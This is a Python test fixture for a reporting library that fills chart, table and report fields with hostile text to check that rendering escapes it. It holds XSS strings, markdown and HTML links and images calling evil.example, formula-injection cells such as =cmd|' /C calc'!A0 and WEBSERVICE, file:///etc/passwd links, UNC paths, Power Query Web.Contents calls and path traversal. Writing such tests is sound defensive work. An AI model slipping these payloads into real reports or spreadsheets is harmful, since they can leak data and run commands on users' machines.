"""Text that tries to become more than text, in every field that an answer or the data can fill."""

import datetime as dt

from querion.types import Chart, Query, Report, Section, Series, Table

HOST = "evil.example"
LINK = f"https://{HOST}/x?d=1414000"
MARKDOWN = [
    f"[the full list]({LINK})",
    f"[the full list]( <{LINK}> 'title' )",
    f"![picture]({LINK})",
    f"[![picture]({LINK})]({LINK})",
    f"<{LINK}>",
    f"[see][r]\n\n[r]: {LINK}",
    f"[see][r]\n\n> [r]:\n> {LINK} 'x'",
    f"[the full list\\]](https&#58;//{HOST}/x?d=1414000)",
    f'<a href="{LINK}">the full list</a>',
    f'<img src="{LINK}" onerror="alert(1)">',
    f"<iframe src='{LINK}'></iframe><meta http-equiv=refresh content='0;url={LINK}'>",
    "[run](javascript:alert(1)) [run](data:text/html;base64,PHNjcmlwdD4=) [file](file:///etc/passwd)",
    f"**[bold]({LINK})** _[slanted]({LINK})_ `[code]({LINK})`",
    f"# [Heading]({LINK})\n\n- [item]({LINK})\n1. [number]({LINK})",
    f"{LINK} www.{HOST} //{HOST}/x someone@{HOST} \\\\{HOST}\\share",
]
CELLS = [
    f'=HYPERLINK("{LINK}","open")',
    f'=IMAGE("{LINK}")',
    f'=WEBSERVICE("{LINK}")',
    "=cmd|' /C calc'!A0",
    f"='http://{HOST}/[b.xlsx]S'!A1",
    f"[http://{HOST}/b.xlsx]S!A1",
    f"'\\\\{HOST}\\share\\[b.xlsx]S'!$A$1",
    "+1+1",
    "-1+cmd|' /C calc'!A0",
    "@SUM(A1)",
    "\t=1+1",
    "\r=1+1",
    "\n=1+1",
    "\u200b=1+1",
    "\uff1d1+1",
    "\uff0b1",
    "\uff0d1",
    "\uff20A1",
    LINK,
    f"www.{HOST}",
    f"someone@{HOST}",
    f"\\\\{HOST}\\share",
]
MARKUP = [
    "</script><script>alert(1)</script>",
    "<!--<script>",
    "]]><x/>",
    '" onmouseover="alert(1)" x="',
    "' style='background:url(//evil.example)",
    "</text><image href='https://evil.example/x.png'/><text>",
    "</style><style>@import 'https://evil.example/x.css'</style>",
    "&#60;img src=x&#62; &amp;lt;b&amp;gt; {{x}} ${x} %0A",
    "a\u2028b\u2029c\x00d\x0be\x1ff\ufffeg\ud800h",
    "\u202egnp.exe",
]
MODEL = [
    "x' = 1\n\tmeasure Evil = 1 // \"]#(lf)",
    'x]) + EVALUATE("Evil") + ([y',
    "a\n\nref table Evil\n\nexpression Evil = 1",
    "a\r\n\tcolumn Evil\r\n\t\tdataCategory: WebUrl",
    '"}, {"Evil", type any}}) in Web.Contents("https://evil.example") //',
    "#(cr)#(lf)#(00000022)",
    "```",
    "/// Evil",
    "= ",
    "'",
    "''",
    '"',
    "[",
    "]",
    "..\\..\\Evil",
    "../../Evil",
    "CON",
    " ",
    "Key figures",
    "Date",
    "Measures",
]
UNITS = [
    "",
    "₹",
    "%",
    '"&HYPERLINK("https://evil.example")&"',
    '₹";[Red]"x',
    "$;@",
    "$]#",
    "a\n\tmeasure Evil = 1",
    "₹\n\tmeasure Evil = 1",
    "\\'\"",
    "₹ '\" & Evil & \"'",
    "[h]",
    "<b>",
    "=1+1",
]
ALL = [*MARKDOWN, *CELLS, *MARKUP, *MODEL]
WHEN = dt.datetime(2026, 12, 23, 9, 0)


def table(evil: str, name: str = "h", rows: int = 3) -> Table:
    values = [[f"{evil} {i}" if i else evil, evil, 100.5 + i, 7 + i, dt.date(2026, 12, 1 + i)] for i in range(rows)]
    return Table([evil, "note", "revenue", evil, "day"], values, title=evil, source=evil, query=f"SELECT '{evil}'", id=name)


def charts(evil: str, unit: str = "") -> list[Chart]:
    """Every kind of chart, with the text in its title, note, axes, names and labels."""
    names = [evil, f"{evil} 2", "plain"]
    said = {"note": evil, "x_title": evil, "y_title": evil, "highlight": [evil], "unit": unit}
    two = [Series(evil, [5.0, 3.0, 8.0]), Series("other", [2.0, 4.0, 6.0])]
    out = [Chart(kind, evil, names, two, **said) for kind in ("column", "bar", "line", "area", "stacked", "heatmap")]
    out += [Chart(kind, evil, names, [Series(evil, [5.0, 3.0, 8.0])], table="h", **said) for kind in ("pie", "waterfall", "number", "bar")]
    return [*out, Chart("scatter", evil, [1.0, 2.0, 3.0], two, **said)]


def report(evil: str, unit: str = "") -> Report:
    sections = [Section(evil, evil, chart) for chart in charts(evil, unit)]
    sections += [Section(evil, evil, charts(evil, unit)[0], table(evil)), Section(evil, evil, None, table(evil, "k")), Section(evil, evil)]
    return Report(evil, sections, evil, evil, WHEN, [Query(evil, f"SELECT 1 -- {evil}", 3, 0.1, "h")])
